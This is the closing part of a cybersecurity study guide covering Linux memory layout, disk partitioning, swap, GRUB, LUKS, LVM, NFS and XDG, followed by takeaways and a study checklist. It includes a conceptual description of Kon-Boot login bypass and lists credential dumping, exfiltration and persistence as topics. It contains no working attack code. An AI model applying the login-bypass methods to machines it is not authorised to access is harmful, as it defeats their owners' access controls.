```

### Memory Segments

```
High Address
    ┌─────────────────┐
    │  Kernel Space   │
    ├─────────────────┤
    │  Stack          │ (grows down)
    │  [local vars]   │
    ├─────────────────┤
    │  [gap]          │
    ├─────────────────┤
    │  Heap           │ (grows up)
    │  [dynamic mem]  │
    ├─────────────────┤
    │  BSS            │ (uninitialized globals)
    │  Data           │ (initialized globals)
    │  Text           │ (executable code)
    └─────────────────┘
Low Address
```

---

## PART 43: PARTITIONING & STORAGE

### MBR (Master Boot Record)

**MBR** is the old-style disk partitioning:
```
Sector 0:
- Boot code (446 bytes)
- Partition table (64 bytes)

Limitations:
- Max 4 primary partitions
- Max 2TB disk size
- One partition can be "extended"
- Extended can contain logical partitions
```

### GPT (GUID Partition Table)

**GPT** is modern disk partitioning:
```
Advantages:
- 128 partitions
- 9.4 zettabytes max disk size
- UEFI (Unified Extensible Firmware Interface)
- Backup partition table
- CRC checking
```

---

## PART 44: SWAP & VIRTUAL MEMORY

**Why Swap?**

```
Physical RAM: 8GB
Running programs need: 12GB
Swap partition: 4GB on disk

When RAM full:
1. Kernel identifies unused memory pages
2. Writes to swap partition
3. Frees RAM for active use
4. If page needed again, swaps back in

Cost: Disk is ~1000x slower than RAM
Result: System slows down but keeps working
```

**Windows:**
- Uses `pagefile.sys` (on C: drive)
- Less efficient than dedicated Linux swap

**Linux:**
- Dedicated swap partition (better performance)
- Can use swap file instead of partition

---

## PART 45: GRUB & DUAL BOOT

**GRUB (Grand Unified Bootloader)** manages boot process:

### Windows + Linux Dual Boot

```
Installation Order MATTERS:

CORRECT:
1. Install Windows first (overwrites MBR)
2. Install Linux (GRUB detects Windows)
3. GRUB menu shows both at boot
4. Choose Windows or Linux

WRONG:
1. Install Linux first (GRUB in MBR)
2. Install Windows (overwrites MBR with Windows bootloader)
3. Linux is inaccessible
4. Fix: Boot Linux USB, reinstall GRUB
```

---

## PART 46: ENCRYPTION CONCEPTS

### LUKS (Linux Unified Key Setup)

**LUKS** is full-disk encryption for Linux:

```
Architecture:
┌──────────────────┐
│ User Passphrase  │
│ (entered at boot)│
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│ Master Key       │ (encrypted with passphrase)
│ (unlocks data)   │
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│ Encrypted Data   │
│ (entire disk)    │
└──────────────────┘

LUKS Features:
- Multiple passphrases (key slots)
- Can change passphrase without re-encrypting
- Key slot compromise doesn't affect others
```

### Cold Boot Attack Risk

```
Encrypted disk + Hibernation = Vulnerability

When system hibernates:
RAM written to disk (hibernation file)
RAM contents include encryption keys
Attacker can extract keys from hibernation file

Defense:
- Disable hibernation on encrypted systems
- Encrypt swap partition
- Use encrypted hibernation
```

---

## PART 47: LVM (LOGICAL VOLUME MANAGEMENT)

**LVM** provides dynamic storage allocation:

```
Traditional:
Partition → Fixed size → Filesystem
Problem: Resizing requires reboot, downtime, risky

LVM:
Physical Volume (PV)
    ↓
Volume Group (VG) - combine multiple PVs
    ↓
Logical Volume (LV) - flexible size
    ↓
Filesystem

Benefits:
✅ Resize LVs on-the-fly
✅ Span multiple physical disks
✅ Create snapshots for backups
✅ Move data between disks while running
✅ Hot-add new disks to VG

Example:
pvs                                    # Physical volumes
vgs                                    # Volume groups
lvs                                    # Logical volumes
lvcreate -L 10G -n data my_vg         # Create 10GB LV
lvresize -L +5G /dev/my_vg/data       # Grow by 5GB
lvremove /dev/my_vg/data              # Remove LV
```

---

## PART 48: NFS (NETWORK FILE SYSTEM)

**NFS** allows mounting remote filesystems locally:

```bash
# Server exports directory
echo "/home/shared *(rw,sync)" >> /etc/exports
exportfs -a

# Client mounts
mount -t nfs server.ip:/home/shared /mnt/shared

# Now /mnt/shared contains remote files
# As if they were local!
```

**Security Concerns:**
- NFS authentication weak (IP-based)
- Can spoof IP to access shares
- Use NFSv4 with Kerberos
- Restrict to specific IPs

---

## PART 49: XDG BASEDIRECTORY SPECIFICATION

**XDG** defines where user files should be stored in Linux:

```bash
~/.config/      # Configuration files
~/.cache/       # Cached data (safe to delete)
~/.local/share/ # User data files
~/.local/bin/   # User scripts/binaries

Examples:
~/.config/firefox/         # Firefox settings
~/.cache/chromium/        # Chrome cache
~/.local/share/applications/ # Desktop files
```

---

## PART 50: AUTHENTICATION BYPASS & KON-BOOT

### Kon-Boot

**Kon-Boot** is a tool/bootable ISO that bypasses login:

```
How it works:
1. Boot from Kon-Boot USB/ISO
2. Modifies kernel on-the-fly
3. Bypasses Windows/Mac/Linux login
4. Doesn't change passwords
5. Just skips authentication check

Limitations:
- Only works on some OS/kernel versions
- Detected by some security tools
- Requires physical access to machine
- May not work with TPM (Trusted Platform Module)
```

### Skipping Windows Account Requirement

During Windows installation:
```
1. When prompted for Microsoft account
2. Disconnect network cable
3. Can't sign in to Microsoft account
4. Creates local user instead
5. Bypass forced Microsoft account
```

---

## KEY TAKEAWAYS

**Automation Benefits:**
- Scales manual tasks to handle thousands of items
- Eliminates human error through consistent execution
- Saves time (hours of work → minutes)
- Enables continuous monitoring and patching

**Shell Scripting:**
- Bash is essential for Linux automation
- Piping and redirection are powerful
- Error handling (`$?`) is critical
- Logging helps troubleshoot failures

**Programming:**
- Python is best for rapid security tool development
- C/C++ needed for performance-critical exploits
- Each language has strengths in different areas

**Password Cracking:**
- Custom wordlists are often more effective
- Hashcat + GPU is 100x faster than CPU
- Understanding hash types is essential

**Logging & Analysis:**
- Grep, awk, sed are powerful for log parsing
- Automation detects intrusions faster
- Regular log reviews catch suspicious activity

**System Architecture:**
- Understand CPU architectures for binary compatibility
- Memory management (stack vs heap) affects security
- Boot process critical for rootkit prevention
- Storage concepts (LVM, partitions) important for hardening

**Network & Security:**
- File integrity monitoring catches intrusions
- System hardening tools automate security
- Multiple security layers (AppArmor, SELinux) protect
- Understanding Linux/Windows deeply is essential

---

## STUDY CHECKLIST - SECTION 9: AUTOMATION, SCRIPTING, PROGRAMMING & SECURITY TOOLS

### Fundamentals
- [ ] What is automation and why does it matter in cybersecurity?
- [ ] What are STDIN, STDOUT, and STDERR?
- [ ] What is the difference between `>` and `>>`?
- [ ] What does the `|` pipe operator do?
- [ ] What is the difference between local and environment variables?
- [ ] What does `$?` represent?
- [ ] How do you add a directory to PATH?

### Linux & Bash
- [ ] What are the most important Linux commands for security?
- [ ] How do you write a basic Bash script?
- [ ] What are loops, conditionals, and functions in Bash?
- [ ] What is a Makefile and why use it?
- [ ] How do you compile C code with gcc?
- [ ] How do you cross-compile for different architectures?
- [ ] What are shell initialization files (.bashrc, .profile)?
- [ ] What is PAM (Pluggable Authentication Modules)?
- [ ] What are AppArmor and SELinux?
- [ ] What are TCP Wrappers?

### Linux Advanced
- [ ] What are the different network interface naming schemes?
- [ ] What is NFS and what are its security concerns?
- [ ] What is XDG BaseDirectory specification?
- [ ] What are special file types (character, block, socket)?
- [ ] What is LVM and why use it?
- [ ] What are MBR and GPT partitions?
- [ ] What is LUKS encryption?
- [ ] What is swap and why do we need it?
- [ ] What is GRUB and how does dual-boot work?
- [ ] What are the 5 boot stages in Linux?
- [ ] What are rootkit levels?
- [ ] What is the difference between stack and heap?
- [ ] What are memory segments (text, data, BSS, heap, stack)?

### Programming & Scripting
- [ ] What are regular expressions and how do you use them?
- [ ] What is PowerShell and when do you use it?
- [ ] Why is Python useful for security work?
- [ ] How do you write a basic Python socket scanner?
- [ ] What are wordlists and how do you create them?
- [ ] What are hash types and their identifying characteristics?
- [ ] What is an API and REST?
- [ ] What is Git and what are security risks?
- [ ] What is DNS exfiltration?
- [ ] What is ICMP and HTTP exfiltration?

### Security Tools & Analysis
- [ ] How do you analyze logs with grep, awk, and sed?
- [ ] What Windows security tools exist (Procmon, PEiD, dnSpy)?
- [ ] What Linux monitoring tools exist (htop, iotop, nethogs)?
- [ ] What is packet analysis (Wireshark, tcpdump, tshark)?
- [ ] What are the main Windows authentication concepts?
- [ ] What are Windows registry hives?
- [ ] What is credential dumping (samdump2, Mimikatz)?
- [ ] What are Windows file systems (FAT32, NTFS, ExFAT)?
- [ ] What are critical Windows paths?

### Red & Blue Team
- [ ] What are red team scripting techniques?
- [ ] What is persistence (cron, registry)?
- [ ] What are blue team detection scripts?
- [ ] What is intrusion detection?
- [ ] What are system hardening tools (lynis, rkhunter)?
- [ ] What is AIDE file integrity monitoring?

### Data & Encoding
- [ ] What are data encoding methods (Base64, Hex, URL)?
- [ ] How do you encode/decode data?
- [ ] What is covert channel communication?

### Infrastructure
- [ ] What is Kali Linux and what architectures does it support?
- [ ] What are other security distributions?
- [ ] What is virtualization (VirtualBox, Vagrant)?
- [ ] What are CPU architectures (i386, i686, x86_64, ARM)?
- [ ] What is multi-processing and context switching?
- [ ] What is Debian packaging (dpkg, apt, .deb)?
- [ ] What is the repository system?
- [ ] What is udeb?

### System & Security
- [ ] What are common CVEs and their exploits?
- [ ] How do you schedule tasks on Linux (cron) and Windows?
- [ ] What are security best practices for automation scripts?
- [ ] What is Kon-Boot and authentication bypass?
- [ ] What are Linux artifacts and important files?

---

**Total Study Questions:** 150+ concepts to master